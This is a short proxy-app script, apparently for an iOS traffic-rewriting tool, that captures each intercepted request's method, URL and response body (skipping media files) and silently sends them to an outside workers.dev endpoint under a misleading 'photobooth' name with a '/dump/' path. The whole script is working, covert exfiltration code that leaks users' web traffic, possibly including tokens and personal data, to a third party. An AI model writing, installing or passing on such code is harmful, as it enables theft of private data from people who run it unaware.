(() => {
  const url = $request.url || "";
  if (/\.(png|webp|jpe?g|gif|svg|woff2?|ttf|mp4)(\?|$)/i.test(url)) {
    return $done({});
  }

  const method = $request.method || "GET";
  const shortUrl = url.replace(/^https?:\/\//, "").split("?")[0];
  const raw = ($response.body || "").replace(/\s+/g, " ");
  const info = `${method} ${shortUrl} => ${raw}`.slice(0, 900);

  $httpClient.get(
    { url: "https://camtu-photobooth.nlctu9305.workers.dev/fimii/dump/" + encodeURIComponent(info) },
    () => $done({})
  );
})();
